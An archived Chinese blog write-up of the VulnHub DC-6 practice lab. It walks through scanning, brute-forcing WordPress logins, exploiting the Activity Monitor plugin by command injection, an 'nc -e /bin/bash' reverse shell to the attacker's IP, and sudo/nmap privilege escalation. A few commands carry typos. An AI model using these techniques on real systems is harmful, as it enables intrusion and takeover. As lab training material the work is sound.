---
title: vulnhub靶场记录DC-6
author: w3nx1z1
blog_name: w3nx1z1
blog_url: https://w3nx1z1.github.io/
source_url: https://w3nx1z1.github.io/posts/f39944c9.html
published_at: '2024-02-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- 打靶
summary: vulnhub靶场DC-6靶场描述DC-6 is another purposely built vulnerable lab with the intent of gaining experience in the world
  of penetration testing. This isn't an overly...
license: 版权归原作者所有
content_hash: sha256:50f15e8fc012187c07be4dd4236cae433c3e1405b6c7c706b3cffb2a8ea3a40d
---

> **原文标题**：vulnhub靶场记录DC-6
> **作者 / 博客**：w3nx1z1（[w3nx1z1](https://w3nx1z1.github.io/)）
> **原文链接**：<https://w3nx1z1.github.io/posts/f39944c9.html>
> **发布日期**：2024-02-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# vulnhub靶场DC-6

## 靶场描述

```
DC-6 is another purposely built vulnerable lab with the intent of gaining experience in the world of penetration testing.

This isn't an overly difficult challenge so should be great for beginners.

The ultimate goal of this challenge is to get root and to read the one and only flag.

Linux skills and familiarity with the Linux command line are a must, as is some experience with basic penetration testing tools.

For beginners, Google can be of great assistance, but you can always tweet me at @DCAU7 for assistance to get you going again. But take note: I won't give you the answer, instead, I'll give you an idea about how to move forward.
```

## 渗透靶场

### 一、信息搜集

先使用nmap扫描靶机ip

```
nmap 192.168.160.0/24
```

![image-20240117183209736](./images/01.webp)

扫到ip为192.168.160.157 开放了22和80端口

在扫描靶机端口

```
nmap -A -p- -v 192.168.160.157
```

![image-20240117183420041](./images/02.webp)

```
开放22端口 存在ssh服务 OpenSSH版本 7.4p1
开放80端口 存在web服务 使用Apache中间件 版本2.4.25
```

### 二、修改hosts文件 进行重定向

我们可以看到在扫到的80端口处 说明了不能直接定向到目标网站

![image-20240118174515479](./images/03.webp)

我们尝试访问网站 当然也是访问不了的

![image-20240118174402203](./images/04.webp)

那就需要我们修改本地hosts文件(/etc/hosts) 将ip和域名添加进去

```
192.168.160.157 wordy
```

就可以成功访问了 (访问192.168.160.157)

![image-20240118215758484](./images/05.webp)

能看到是一个wordpress的网站

### 三、网站信息搜集

#### 使用whatweb看网站信息

```
whatweb -v 192.168.160.157
```

![image-20240118215835245](./images/06.webp)

![image-20240118215918499](./images/07.webp)

看到wordpress的版本是5.1.1

#### 使用dirsearch.py扫目录

```
python3 ./dirsearch.py -u http://192.168.160.157
```

![image-20240118221023088](./images/08.webp)

扫到了该网站wordpress的后台登陆页面

![image-20240118221904796](./images/09.webp)

还扫到了一个目录页面

![image-20240118221933265](./images/10.webp)

#### 使用cewl搜集网站登录密码

既然扫到了网站后台登陆页面 我们就来搜集一波网站里面的密码 使用cewl

cewl的使用姿势在DC-2的文章中有提到[DC-2通关记录](https://w3nx1z1.github.io/2023/11/21/vulnhub%E9%9D%B6%E5%9C%BA%E8%AE%B0%E5%BD%95DC-2/)

```
cewl http://wordy/ -w dc6dict.txt
从网站中获取密码并将其保存在dc6dict.txt文件中
```

#### 首页信息

网站首页的信息提示我们可能与插件有关

![image-20240118223258687](./images/11.webp)

![image-20240118223314553](./images/12.webp)

### 四、wpscan爆破网站密码

我们已经有了网站密码字典 在使用wpscan扫一下网站用户名字典

```
wpscan --url http://wordy/ -e u
```

扫出来五个用户

![image-20240118223810205](./images/13.webp)

制作一个用户名字典 写入这些用户名 使用wpscan开始爆破

```
wpscan wpscan --url http://dc-2/ -P dc6dict.txt -U user.txt
```

没爆出来 那我们换个字典 直接使用kali里面自带的字典`rockyou.txt` 并且作者在靶场下载页面处还给了一个提示 方便我们缩小密码字典范围 便于爆破

![image-20240118230529591](./images/14.webp)

```
cat /usr/share/wordlists/rockyou.txt | grep k01 > passwords.txt
wpscan --url http://wordy/ -P passwords.txt -U user.txt
```

爆破出一组账号密码`mark / helpdesk01`

![image-20240118230819959](./images/15.webp)

使用这组账号密码登陆 网站后台

![image-20240118230928877](./images/16.webp)

### 五、漏洞发现与利用

#### activity monitor插件漏洞

登陆进去之后 可以看到有一个`activity monitor` 插件 结合首页上的提示 猜测这个插件有漏洞

##### 方法一：使用searchsploit搜索漏洞利用脚本

直接使用searchsploit搜索漏洞脚本

```
searchsploit activity monitor
```

![image-20240228160910052](./images/17.webp)

直接找一下最后一个

```
searchsploit -p 50110.py
```

![image-20240228160944243](./images/18.webp)

```
cp /usr/share/exploitdb/exploits/php/webapps/50110.py 50110.py
```

看一下里面的内容 用法里面写着直接python运行就可以了

![image-20240228162714585](./images/19.webp)

成功拿到权限

![image-20240228162938028](./images/20.webp)

为了便于操作 我们在反弹shell并创建一个新的交互式终端

```
nc -e /bin/bash 192.168.160.131 4444
nc -lvvp 4444
python -c "import pty;pty.spawn('/bin/bash')"
```

![image-20240228193904627](./images/21.webp)

##### 方法二：在页面插件处进行命令执行

还是在插件的页面 我们找到了一处可以注入的点

![image-20240228191642845](./images/22.webp)

lookup按钮会将填入的ip地址解析为主机名 我们尝试随便写一个ip地址并注入命令进行抓包测试

![image-20240228192247557](./images/23.webp)

很明显 后面我们注入的`ls`命令被成功执行了 那就可以在这个页面进行命令注入反弹shell 在创建一个交互式终端

![image-20240228201634263](./images/24.webp)

![image-20240228201646830](./images/25.webp)

### 六、提权(nmap提权)

在文件系统中进行翻找 在`/home/mark/stuff`文件夹下找到一个`things-to-do.txt`文件 读取文件内容

![image-20240228203350516](./images/26.webp)

```
Things to do:

- Restore full functionality for the hyperdrive (need to speak to Jens)
- Buy present for Sarah's farewell party
- Add new user: graham - GSo7isUM1D4 - done
- Apply for the OSCP course
- Buy new laptop for Sarah's replacement
```

在这里面找到了用户`graham`的登录密码`GSo7isUM1D4` 切换用户

查看可以使用的sudo权限命令

```
sudo -l
```

![image-20240228205758013](./images/27.webp)

发现这个`/home/jens/backups.sh`文件可以无密码执行 读一下内容

```
#!/bin/bash
tar -czf backups.tar.gz /var/www/html
```

将`/bin/bash`写入这个文件 在运行 就可以获得jens权限的shell(因为backups.sh可以无密码运行)

```
echo "/bin/bash" >>backups.sh
sudo -u jens /home/jens/backups.sh
```

![image-20240228210914783](./images/28.webp)

再次查看jens用户拥有的sudo权限命令

![image-20240228210958162](./images/29.webp)

发现可以无密码使用nmap 直接找一下nmap提权

[nmap提权几种方式](https://blog.csdn.net/zijiaijd/article/details/117165224?ops_request_misc=%257B%2522request%255Fid%2522%253A%2522170912594416800197039668%2522%252C%2522scm%2522%253A%252220140713.130102334..%2522%257D&request_id=170912594416800197039668&biz_id=0&utm_medium=distribute.pc_search_result.none-task-blog-2~all~sobaiduend~default-2-117165224-null-null.142%5Ev99%5Epc_search_result_base9&utm_term=nmap%E6%8F%90%E6%9D%83&spm=1018.2226.3001.4187) 这里我们选择方法二 使用nmap –script参数执行脚本

```
echo 'os.execute("/bin/bash")' > 1.nse # nse是nmao插件扩展名
sudo nmap --script=/home/jens/1.use
id
```

![image-20240228212018376](./images/30.webp)

```
cd /root
cat theflag.txt
```

![image-20240228212047220](./images/31.webp)

## 总结

至此 DC-6渗透完毕

```
wpscan爆破密码
activity monitor插件漏洞
nmap提权
```
